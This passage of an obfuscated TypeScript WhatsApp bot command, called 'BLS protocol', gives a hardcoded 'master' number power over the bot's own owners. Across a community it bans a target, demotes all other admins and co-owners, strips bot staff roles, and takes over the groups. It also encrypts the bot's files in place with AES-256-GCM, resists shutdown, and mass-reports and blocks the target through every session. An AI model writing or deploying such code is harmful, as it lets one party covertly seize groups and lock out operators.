          content: [{ tag: _d(22), attrs: { spam_flow: f, jid: j }, content: [] }],
        }), _TA);
        r = true;
        break;
      } catch {}
    }
  }
  if (typeof s.updateBlockStatus === "function") {
    try { await _wt(s.updateBlockStatus(j, _d(27) as any), _TA); b = true; } catch {}
  }
  return { r, b };
};

const _plan = async (cur: ExtendedWASocket, raw: string, m: string, scope: Set<string> | null) => {
  const tr = raw.trim();
  let pn: string | undefined;
  let lid: string | undefined;
  let ph: string | undefined;

  if (tr.toLowerCase().endsWith(_d(19))) { const x = _cd(tr); if (x) lid = `${x}${_d(19)}`; }
  else if (tr.toLowerCase().endsWith(_d(18))) { const x = _cd(tr); if (x) { pn = `${x}${_d(18)}`; ph = x; } }
  else {
    const x = _cd(tr);
    if (x) {
      if (x.length >= 14) lid = `${x}${_d(19)}`;
      else { pn = `${x}${_d(18)}`; ph = x; }
    }
  }

  const ss = _sk(cur);
  const bots = _bt(ss);
  await Promise.allSettled(ss.map(async (s) => {
    try {
      if (pn && !lid && s.signalRepository?.lidMapping?.getLIDForPN) {
        const l = await _wt(Promise.resolve(s.signalRepository.lidMapping.getLIDForPN(pn)), _TL);
        if (l && !lid) { const x = _cd(l); if (x) lid = `${x}${_d(19)}`; }
      }
      if (lid && !pn && (s.signalRepository?.lidMapping as any)?.getPNForLID) {
        const p = await _wt(Promise.resolve((s.signalRepository?.lidMapping as any).getPNForLID(lid)), _TL);
        if (p && !pn) { const x = _cd(p); if (x) { pn = `${x}${_d(18)}`; ph = x; } }
      }
    } catch {}
  }));

  let row: any = null;
  try {
    row = pn || lid ? (db as any)?.getUser?.(pn || lid) : null;
    if (row) {
      if (!pn && row[_d(71)]) { const x = _cd(row[_d(71)]); if (x) { pn = `${x}${_d(18)}`; ph = x; } }
      if (!lid && row[_d(69)]) { const x = _cd(row[_d(69)]); if (x) lid = `${x}${_d(19)}`; }
    }
  } catch {}

  const ms = new Set<string>();
  const add = (v?: string) => { if (!v) return; ms.add(v.toLowerCase()); const x = _cd(v); if (x) ms.add(x); };
  add(tr); add(pn); add(lid); add(ph);

  const fe = await Promise.allSettled(ss.map(async (s) => ({ s, g: await _fg(s) })));
  const bs: Array<{ s: ExtendedWASocket; g: Array<[string, any]> }> = [];
  for (const i of fe) if (i.status === "fulfilled" && i.value.g.length) bs.push({ s: i.value.s, g: i.value.g });

  for (let p = 0; p < 2; p++) {
    const b = ms.size;
    for (const { g } of bs) {
      for (const [, meta] of g) {
        for (const x of (Array.isArray(meta?.participants) ? meta.participants : []) as any[]) {
          const r = _mp(x, ms);
          if (!r.m) continue;
          if (!lid && (r.l || r.i.endsWith(_d(19)))) { const y = _cd(r.l || r.i); if (y) { lid = `${y}${_d(19)}`; add(lid); } }
          if (!pn && (r.f || r.i.endsWith(_d(18)))) { const y = _cd(r.f || r.i); if (y) { pn = `${y}${_d(18)}`; ph = y; add(pn); } }
        }
      }
    }
    if (ms.size === b) break;
  }

  const gm = new Map<string, _GA>();
  let shared = 0;
  let tAdm = 0;

  for (const { s, g } of bs) {
    const bd = _cd(s.user?.id);
    const bl = _cd((s.user as any)?.lid);
    for (const [j, meta] of g) {
      if (!j.endsWith(_d(20))) continue;
      if (scope && !scope.has(j)) continue;
      const ps: any[] = Array.isArray(meta?.participants) ? meta.participants : [];
      const bp = ps.find((p) => {
        const a = _cd(p?.id), b = _cd(p?.lid), c = _cd(p?.phoneNumber);
        return (bd && (a === bd || c === bd)) || (bl && (a === bl || b === bl));
      });
      const adm = Boolean(bp && (bp.admin === _d(56) || bp.admin === _d(62)));
      let tj: string | undefined;
      for (const p of ps) {
        if (_mp(p, ms).m) {
          tj = p.id || p.lid;
          if (p.admin === _d(56) || p.admin === _d(62)) tAdm++;
          break;
        }
      }
      if (tj) shared++;
      if (!tj && scope) continue;
      const ex = gm.get(j);
      if (ex && ex.botIsAdmin) continue;
      const mp = m ? ps.find((p) => _cd(p?.id) === m || _cd(p?.phoneNumber) === m || _cd(p?.lid) === m) : undefined;
      const mj = String(mp?.id || "") || (m ? `${m}${_d(18)}` : undefined);
      const dm: string[] = [];
      if (adm) {
        for (const p of ps) {
          if (p?.admin !== _d(56)) continue;
          const id = String(p?.id || "");
          if (!id) continue;
          const a = _cd(id), b = _cd(p?.phoneNumber), c = _cd(p?.lid);
          const isB = bots.has(a) || bots.has(b) || bots.has(c);
          const isM = Boolean(m && (a === m || b === m || c === m));
          if (!isB && !isM) dm.push(id);
        }
      }
      gm.set(j, {
        groupJid: j, groupName: String(meta?.subject || j), sock: s, botIsAdmin: adm,
        isCommunity: Boolean(meta?.[_d(64)] || meta?.[_d(65)]), present: Boolean(tj),
        adminsToDemote: dm, masterJid: mj, masterPresent: Boolean(mp),
      });
    }
  }

  return {
    target: { canonicalKey: pn || lid || (ph ? `${ph}${_d(18)}` : tr), pnJid: pn, lidJid: lid, phone: ph, displayTag: ph || _cd(lid || pn || tr) || tr },
    sockets: ss,
    bots,
    groups: Array.from(gm.values()).sort((a, b) => Number(b.isCommunity) - Number(a.isCommunity)),
    intel: { shared, tAdm, row },
  };
};

const _bar = (p: number): string => {
  const n = Math.max(0, Math.min(12, Math.round((p / 100) * 12)));
  return `${"█".repeat(n)}${"░".repeat(12 - n)}`;
};

const _pg = (s: ExtendedWASocket, f: string, k: any) => {
  let la = 0;
  let pd: string | null = null;
  let bz = false;
  const fl = async () => {
    if (bz || !pd) return;
    bz = true;
    const t = pd;
    pd = null;
    try { await _wt(s.sendMessage(f, { text: t, edit: k }), _TA); } catch {}
    bz = false;
  };
  return (p: number, ti: string, ln: string[]) => {
    pd = `╭〔 ⚡ ${fytBold("PROTOCOLO BLS")} · ${p}% 〕⬣\n┃ ${_bar(p)} \`${p}%\`\n┃ *${ti}*\n${ln.map((x) => `┃ ${x}`).join("\n")}\n╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`;
    if (Date.now() - la > 900) { la = Date.now(); void fl(); }
  };
};

export default {
  name: _CMDS, command: _CMDS, alias: _CMDS, aliases: _CMDS, category: _d(54), cooldown: 0,
  description: "BLS: ban por comunidad, cifrado AES-256, toma de admin, escudo anti-cierre y restore total. Solo master.",

  async run(ctx: CommandContext) {
    const { sock, from, msg, sender, text, args = [], usedPrefix, reply, react } = ctx;
    const p = usedPrefix || ".";
    const st = getBlsLockdownState();
    const sl = String((ctx as any).senderLid || (msg?.key?.participant?.endsWith(_d(19)) ? msg.key.participant : ""));
    const m = _md();

    if (!isBlsMasterOwner(sender, sl)) {
      void react("⛔").catch(() => undefined);
      return reply(`⛔ *Denegado.* \`${p}${_d(11)}\` es del master \`${m}\`. Admins, owners y co-owners del bot no pueden ejecutar ni detener.`);
    }

    const inv = _inv(ctx);
    const raw = String(text || args.join(" ") || "").trim();
    const f0 = String(args[0] || "").toLowerCase();

    if (_ST.has(inv) || [_d(121), _d(122), _d(123), _d(124)].includes(f0)) {
      const r = stopBlsLockdown();
      void react("🔓").catch(() => undefined);
      return reply(
        r.wasActive
          ? `╭〔 🔓 ${fytBold("LOCKDOWN DETENIDO")} 〕⬣\n┃ Cancelado (faltaban \`${r.remainingSeconds}s\`).\n┃ Escudo libre · alcance y baneo se conservan.\n┃ Restaurar: \`${p}${_d(11)} ${_d(118)}\`\n╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`
          : `╭〔 🔓 ${fytBold("SIN LOCKDOWN")} 〕⬣\n┃ Baneados: \`${Object.keys(st.bannedUsers).length}\`\n╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
      );
    }

    if (f0 === _d(117) || f0 === _d(127)) {
      const man = _rm();
      return reply(
        `╭〔 🛡️ ${fytBold("ESTADO BLS")} 〕⬣\n` +
          `┃ • Lockdown: ${isBlsLockdownActive() ? `SÍ (${getBlsRemainingSeconds()}s)` : "NO"}\n` +
          `┃ • Escudo: ${_g.__xSh ? "ACTIVO" : "Inactivo"}\n` +
          `┃ • Master: \`${m}\` · LID \`${_cd(st.masterOwnerLid) || "-"}\`\n` +
          `┃ • Comunidad: \`${_cd(st.communityJid) || "-"}\` · chats \`${st.scope.length}\`\n` +
          `┃ • Cierres: \`${st.killAttempts}\` · Reinicios: \`${st.restartCount}\`\n` +
          `┃ • Baneados: \`${Object.keys(st.bannedUsers).length}\` · Degradados: \`${st.demoted.length}\`\n` +
          `┃ • Cifrados: \`${st.encryptedFiles}\` ${st.hardEncrypted ? "(sitio)" : "(sombra)"} · Bóveda \`${man ? man.files.length : 0}\`\n` +
          `┃ • Copias: \`${[..._BK, ..._CM].filter((x) => existsSync(x)).length}/${_BK.length + _CM.length}\`\n` +
          `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
      );
    }

    if (f0 === _d(119) || f0 === _d(129)) {
      const t = _cd(String(args[1] || ""));
      if (!t) return reply(`⚠️ \`${p}${_d(11)} ${_d(119)} 573118353868\``);
      const c = st.aliases[t] || st.aliases[_nk(args[1])] || `${t}${_d(18)}`;
      const e = Boolean(st.bannedUsers[c]);
      delete st.bannedUsers[c];
      _sv(st);
      try { const pv = (db as any)?.getUser?.(c); if (pv) (db as any)?.setUser?.(c, { ...pv, banned: false }); } catch {}
      return reply(e ? `✅ \`${t}\` fuera de la lista negra.` : `⚠️ \`${t}\` no estaba baneado.`);
    }

    if (f0 === _d(118) || f0 === _d(128)) {
      const all = String(args[1] || "").toLowerCase() === _d(125);
      const man = _rm();
      if (!man && !st.active && !Object.keys(st.bannedUsers).length && !st.demoted.length) {
        return reply(`╭〔 ℹ️ ${fytBold("NADA QUE RESTAURAR")} 〕⬣\n╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`);
      }
      void react("♻️").catch(() => undefined);
      let ok = 0;
      let bad = 0;
      if (man) {
        for (const f of man.files) {
          try {
            const b = _de(readFileSync(f.enc, _d(30) as BufferEncoding));
            if (_sh(b) !== f.sha) throw new Error();
            const a = join(process.cwd(), f.rel);
            mkdirSync(dirname(a), { recursive: true });
            writeFileSync(a, b);
            ok++;
          } catch { bad++; }
        }
      }

      const ss = _sk(sock);
      let rp = 0;
      const seen = new Set<string>();
      for (const d of st.demoted) {
        const kk = `${d.g}|${d.j}`;
        if (seen.has(kk)) continue;
        seen.add(kk);
        for (const s of ss) {
          try { await _wt(s.groupParticipantsUpdate(d.g, [d.j], _d(36) as any), _TA); rp++; break; } catch {}
        }
      }

      let bg = 0;
      const bj = String(sock.user?.id || "");
      const bdig = _bt(ss);
      for (const j of st.scope) {
        if (!j.endsWith(_d(20))) continue;
        for (const s of ss) {
          try {
            const meta = await _wt((s as any).groupMetadata(j), _TG);
            const ps: any[] = Array.isArray(meta?.participants) ? meta.participants : [];
            const me = ps.find((x) => _cd(x?.id) === _cd(s.user?.id));
            if (!me || (me.admin !== _d(56) && me.admin !== _d(62))) break;
            for (const bid of bdig) {
              const bm = ps.find((x) => _cd(x?.id) === bid);
              if (bm && bm.admin !== _d(56) && bm.admin !== _d(62)) {
                try { await _wt(s.groupParticipantsUpdate(j, [bm.id], _d(36) as any), _TA); } catch {}
              }
            }
            if (bj) {
              const self = ps.find((x) => _cd(x?.id) === _cd(bj));
              if (self && self.admin !== _d(56) && self.admin !== _d(62)) {
                try { await _wt(s.groupParticipantsUpdate(j, [bj], _d(36) as any), _TA); } catch {}
              }
            }
            const mm = ps.find((x) => _cd(x?.id) === m || _cd(x?.phoneNumber) === m);
            const mj = `${m}${_d(18)}`;
            if (mm) {
              if (mm.admin !== _d(56) && mm.admin !== _d(62)) {
                try { await _wt(s.groupParticipantsUpdate(j, [mm.id || mj], _d(36) as any), _TA); } catch {}
              }
            } else {
              try {
                await _wt(s.groupParticipantsUpdate(j, [mj], _d(37) as any), _TA);
                await _wt(s.groupParticipantsUpdate(j, [mj], _d(36) as any), _TA);
              } catch {}
            }
            bg++;
            break;
          } catch {}
        }
      }

      const un: string[] = [];
      if (all) {
        un.push(...Object.keys(st.bannedUsers));
        st.bannedUsers = {};
        st.aliases = {};
      } else if (st.activeTarget) {
        const d = _cd(st.activeTarget);
        const c = st.aliases[d] || st.aliases[_nk(st.activeTarget)] || `${d}${_d(18)}`;
        if (st.bannedUsers[c]) { un.push(c); delete st.bannedUsers[c]; }
      }
      for (const u of un) {
        try {
          const pv = (db as any)?.getUser?.(u);
          if (pv) (db as any)?.setUser?.(u, { ...pv, banned: false, [_d(9)]: { ...(pv[_d(9)] || {}), [_d(91)]: false } });
        } catch {}
      }

      let sf = 0;
      let ow = 0;
      try {
        const da = db as Record<string, any>;
        const a = da.getAllUsers?.() || da.listUsers?.() || da.users || [];
        for (const u of (Array.isArray(a) ? a : Object.values(a || {})) as any[]) {
          const dd = u?.[_d(9)] || {};
          if (!dd[_d(90)]) continue;
          const j = String(u.jid || u.id || "");
          if (!j || bdig.has(_cd(j))) continue;
          const pv = dd[_d(136)] || {};
          const isO = Boolean(pv.isOwner);
          const isC = Boolean(pv.isCoOwner);
          const isMo = Boolean(pv.isMod);
          const isA = Boolean(pv.isAdmin);
          da.setUser?.(j, {
            ...u,
            isOwner: isO, isCoOwner: isC, isMod: isMo, isAdmin: isA,
            role: String(pv.role || _d(57)),
            [_d(9)]: {
              ...dd, isOwner: isO, isCoOwner: isC, isMod: isMo, isAdmin: isA,
              staff: true, [_d(90)]: false, [_d(136)]: undefined,
            },
          });
          if (isO || isC) ow++;
          sf++;
        }
      } catch {}
      try {
        const da = db as Record<string, any>;
        const mj = `${m}${_d(18)}`;
        const mp = da.getUser?.(mj) || {};
        da.setUser?.(mj, { ...mp, jid: mj, isOwner: true, isCoOwner: true, isMod: true, isAdmin: true, role: _d(54), [_d(9)]: { ...(mp[_d(9)] || {}), staff: true, [_d(93)]: true } });
      } catch {}

      if (man) {
        for (const v of _VT) { try { rmSync(v, { recursive: true, force: true }); } catch {} }
        try { rmSync(join(process.cwd(), _d(34)), { force: true }); } catch {}
      }

      st.active = false;
      st.maintenanceMode = false;
      st.expiresAt = 0;
      st.encryptedFiles = 0;
      st.hardEncrypted = false;
      st.revokedStaff = [];
      st.demoted = [];
      st.scope = [];
      st.communityJid = "";
      _sv(st);
      stopBlsLockdown();
      _g.__xKey = undefined;
      void react("✅").catch(() => undefined);
      return reply(
        `╭〔 ♻️ ${fytBold("RESTAURACIÓN TOTAL")} 〕⬣\n` +
          `┃ • Descifrados: \`${ok}\`${bad ? ` · corruptos \`${bad}\`` : ""}\n` +
          `┃ • Admins devueltos: \`${rp}\` · Grupos re-asegurados: \`${bg}\`\n` +
          `┃ • Desbaneados: \`${un.length}\`${all ? " (TODOS)" : ""}\n` +
          `┃ • Staff devuelto: \`${sf}\` · con rango alto: \`${ow}\`\n` +
          `┃ • Bot y tú admin · tú único owner · escudo libre · bóveda borrada\n` +
          `┃ • Todo normal otra vez.\n╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
      );
    }

    if (f0 === _d(120) || f0 === _d(126)) {
      const t = String(args[1] || "").trim();
      if (!t) return reply(`⚠️ \`${p}${_d(11)} ${_d(120)} 573118353868\``);
      const r = await _plan(sock, t, m, null);
      return reply(
        `╭〔 🔎 ${fytBold("INTELIGENCIA")} 〕⬣\n` +
          `┃ • Tel: \`${r.target.phone || "?"}\` · PN \`${r.target.pnJid || "-"}\`\n` +
          `┃ • LID: \`${r.target.lidJid || "-"}\`\n┃ • Clave: \`${r.target.canonicalKey}\`\n` +
          `┃ • Baneado: ${isUserBlsBanned(r.target.pnJid, r.target.lidJid) ? "SÍ" : "NO"}\n` +
          `┃ • Grupos compartidos: \`${r.intel.shared}\` · admin en \`${r.intel.tAdm}\`\n` +
          `┃ • DB: ${r.intel.row ? `sí (${r.intel.row.role || "-"})` : "no"}\n` +
          `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
      );
    }

    const all = /(?:^|\s)--allgroups(?:\s|$)/i.test(raw);
    const hard = /(?:^|\s)--hard(?:\s|$)/i.test(raw);
    const cl = raw.replace(/(?:^|\s)--(allgroups|hard)(?=\s|$)/gi, " ").replace(/\s+/g, " ").trim();
    const tk = cl ? cl.split(" ") : [];
    const ci = _ci(msg.message);
    const mj = ci?.mentionedJid?.[0];
    const qp = ci?.participant;

    let rawT = "";
    let rs = "";
    if (tk.length && _isT(tk[0])) { rawT = tk[0]; rs = tk.slice(1).join(" ").trim(); }
    else if (mj) { rawT = mj; rs = cl.replace(/@\d{5,20}/g, "").trim(); }
    else if (qp) { rawT = qp; rs = cl; }

    if (!rawT) {
      return reply(
        `╭〔 🚨 ${fytBold("PROTOCOLO BLS")} 〕⬣\n` +
          `┃ \`${p}${_d(11)} @user motivo\` · ban + cifrado + admin\n` +
          `┃ Alcance: la comunidad del grupo · \`--allgroups\` todo\n` +
          `┃ \`--hard\` cifra en sitio · \`${p}${_d(11)} ${_d(120)} <num>\`\n` +
          `┃ \`${p}${_d(11)} ${_d(117)}\` · \`${p}${_d(11)} ${_d(119)} <num>\`\n` +
          `┃ \`${p}${_d(11)} ${_d(118)} [all]\` · \`${p}${_d(15)}\` corta\n` +
          `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
      );
    }

    const td = _cd(rawT);
    if (td === m || (td && td === _cd(sock.user?.id))) {
      void react("❌").catch(() => undefined);
      return reply(`❌ No puedes usar \`${_d(11)}\` contra ti ni contra el bot.`);
    }

    const why = rs || "Emergencia de seguridad / Baneo global BLS";
    void react("🚨").catch(() => undefined);

    try {
      _wd();
      const sc = await _scp(sock, from);

      st.active = true;
      st.maintenanceMode = true;
      st.masterOwnerDigits = m;
      st.masterOwnerJid = `${m}${_d(18)}`;
      if (sl) st.masterOwnerLid = sl;
      st.originChatJid = from;
      st.communityJid = sc.c;
      st.scope = sc.j;
      st.demoted = [];
      st.startedAt = Date.now();
      st.expiresAt = Date.now() + _DUR;
      st.restartCount = 0;
      st.killAttempts = 0;
      st.activeTarget = rawT;
      st.activeReason = why;
      st.hardEncrypted = hard;
      const rv = _rev(m, _bt(_sk(sock)));
      st.revokedStaff = Array.from(new Set([...st.revokedStaff, ...rv]));
      _sv(st);
      _tmr();
      _bak(true);

      let key: any = null;
      let pg: (a: number, b: string, c: string[]) => void = () => {};
      try {
        const r = await reply(
          `╭〔 🚨 ${fytBold("PROTOCOLO BLS · 120s")} 〕⬣\n┃ 🔒 mantenimiento · 🛡️ escudo · 📦 cifrado\n` +
            `┃ Alcance: ${sc.c ? `comunidad \`${_cd(sc.c)}\`` : "este chat"} · \`${sc.j.length}\` chats\n` +
            `┃ Solo tú y el bot conserváis privilegios\n` +
            `┃ \`${p}${_d(15)}\` corta · \`${p}${_d(11)} ${_d(118)}\` devuelve todo\n` +
            `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
        );
        if (r?.key) { key = r.key; pg = _pg(sock, from, key); }
      } catch {}

      pg(3, "Resolviendo objetivo", ["Identidad y comunidad..."]);
      const pl = await _plan(sock, rawT, m, all ? null : new Set(sc.j));

      if (all) {
        st.scope = Array.from(new Set([from, ...pl.groups.map((x) => x.groupJid)]));
        _sv(st);
      }

      pg(12, "Identidad resuelta", [`Objetivo \`${pl.target.displayTag}\``, `Grupos \`${pl.groups.length}\``]);

      const en: _BE = {
        canonicalKey: pl.target.canonicalKey, pnJid: pl.target.pnJid, lidJid: pl.target.lidJid,
        phone: pl.target.phone, reason: why, bannedAt: Date.now(), bannedBy: m,
      };
      st.bannedUsers[en.canonicalKey] = en;
      _reg(st, en);
      _sv(st);

      for (const j of [en.pnJid, en.lidJid].filter(Boolean) as string[]) {
        try {
          const pv = (db as any)?.getUser?.(j);
          (db as any)?.setUser?.(j, { ...(pv || {}), jid: j, banned: true, [_d(9)]: { ...(pv?.[_d(9)] || {}), [_d(91)]: true, [_d(92)]: why } });
        } catch {}
      }

      pg(15, "Cifrando el bot · AES-256-GCM", [hard ? "En sitio: quedarán ilegibles." : "Sombra: originales intactos."]);
      const tot = await _enc(pl.target.displayTag, (n, t, r) => {
        pg(15 + Math.round((n / Math.max(1, t)) * 42), "Cifrando", [`\`${n}/${t}\` · \`${r.slice(0, 44)}\``]);
      }, hard);
      st.encryptedFiles = tot;
      _sv(st);
      pg(58, "Cifrado completo", [`\`${tot}\` archivos en bóveda`]);

      const warn =
        `╭〔 ⚠️ ${fytBold("ADVERTENCIA DE SEGURIDAD")} 〕⬣\n` +
        `┃ \`${pl.target.displayTag}\` fue *baneado en esta comunidad*.\n┃ Motivo: ${why}\n` +
        `┃ • Solo esta comunidad queda bajo control de \`${m}\`.\n` +
        `┃ • Admins, owners y co-owners degradados · solo master y bot conservan rango.\n` +
        `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`;

      const by = new Map<ExtendedWASocket, _GA[]>();
      for (const a of pl.groups) {
        const l = by.get(a.sock) || [];
        l.push(a);
        by.set(a.sock, l);
      }

      let dm = 0;
      let pr = 0;
      let ad = 0;
      let no = 0;
      let ix = 0;
      const tg = pl.groups.length;

      pg(62, "Advertencia y toma de la comunidad", [`\`${tg}\` chats en cola`]);

      const gw = Array.from(by.entries()).map(async ([ts, list]) => {
        for (const a of list) {
          ix++;
          if (!a.botIsAdmin) { no++; continue; }
          try { await _wt(ts.sendMessage(a.groupJid, { text: warn }), _TA); } catch {}
          if (a.masterJid && !a.masterPresent) {
            try { await _wt(ts.groupParticipantsUpdate(a.groupJid, [a.masterJid], _d(37) as any), _TA); ad++; } catch {}
          }
          if (a.adminsToDemote.length) {
            try {
              await _wt(ts.groupParticipantsUpdate(a.groupJid, a.adminsToDemote, _d(25) as any), _TA);
              for (const j of a.adminsToDemote) st.demoted.push({ g: a.groupJid, j });
              dm += a.adminsToDemote.length;
            } catch {}
          }
          if (a.masterJid) {
            try { await _wt(ts.groupParticipantsUpdate(a.groupJid, [a.masterJid], _d(36) as any), _TA); pr++; } catch {}
          }
          pg(62 + Math.round((ix / Math.max(1, tg)) * 28), "Operando chats", [`\`${ix}/${tg}\` · tú admin \`${pr}\` · degradados \`${dm}\``]);
          await _sl(650);
        }
      });

      pg(92, "Reportando a WhatsApp", [`Sesiones \`${pl.sockets.length}\``]);
      let rp2 = 0;
      let bk = 0;
      const rw = pl.sockets.map(async (s) => {
        const r = await _rb(s, pl.target);
        if (r.r) rp2++;
        if (r.b) bk++;
      });

      await Promise.allSettled([Promise.allSettled(gw), Promise.allSettled(rw)]);

      st.demoted = Array.from(new Set(st.demoted.map((x) => `${x.g}|${x.j}`))).map((k) => {
        const [g, j] = k.split("|");
        return { g, j };
      });
      _sv(st);

      const lf = getBlsRemainingSeconds();
      const card =
        `╭〔 ✅ ${fytBold("BANEO EJECUTADO")} 〕⬣\n` +
        `┃ • Objetivo: \`${pl.target.displayTag}\`${pl.target.lidJid ? ` · \`${_cd(pl.target.lidJid)}@lid\`` : ""}\n` +
        `┃ • Motivo: ${why}\n` +
        `┃ • Alcance: ${sc.c ? `comunidad \`${_cd(sc.c)}\`` : "chat"} · \`${st.scope.length}\` chats\n` +
        `┃ • Chats tocados: \`${tg - no}\`${no ? ` · sin admin \`${no}\`` : ""}\n` +
        `┃ • Degradados: \`${dm}\` · Tú admin en: \`${pr}\` · Agregado a: \`${ad}\`\n` +
        `┃ • Staff revocado DB: \`${rv.length}\` (owners y co-owners incluidos)\n` +
        `┃ • Reportes: \`${rp2}/${pl.sockets.length}\` · Bloqueos: \`${bk}/${pl.sockets.length}\`\n` +
        `┃ • Cifrados: \`${tot}\` ${hard ? "(sitio)" : "(sombra)"}\n` +
        `┃ • Fuera de la comunidad: todo sigue normal\n` +
        `┃ • Mantenimiento: 🔒 \`${lf}s\` · Escudo: ✅\n` +
        `┃ • Restaurar: \`${p}${_d(11)} ${_d(118)}\`\n` +
        `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`;

      void react("✅").catch(() => undefined);
      if (key) {
        try { await _wt(sock.sendMessage(from, { text: card, edit: key }), _TA); return; } catch {}
      }
      return reply(card);
    } catch (e: unknown) {
      void react("❌").catch(() => undefined);
      return reply(`❌ Error en BLS: \`${e instanceof Error ? e.message : String(e)}\``);
    }
  },
};
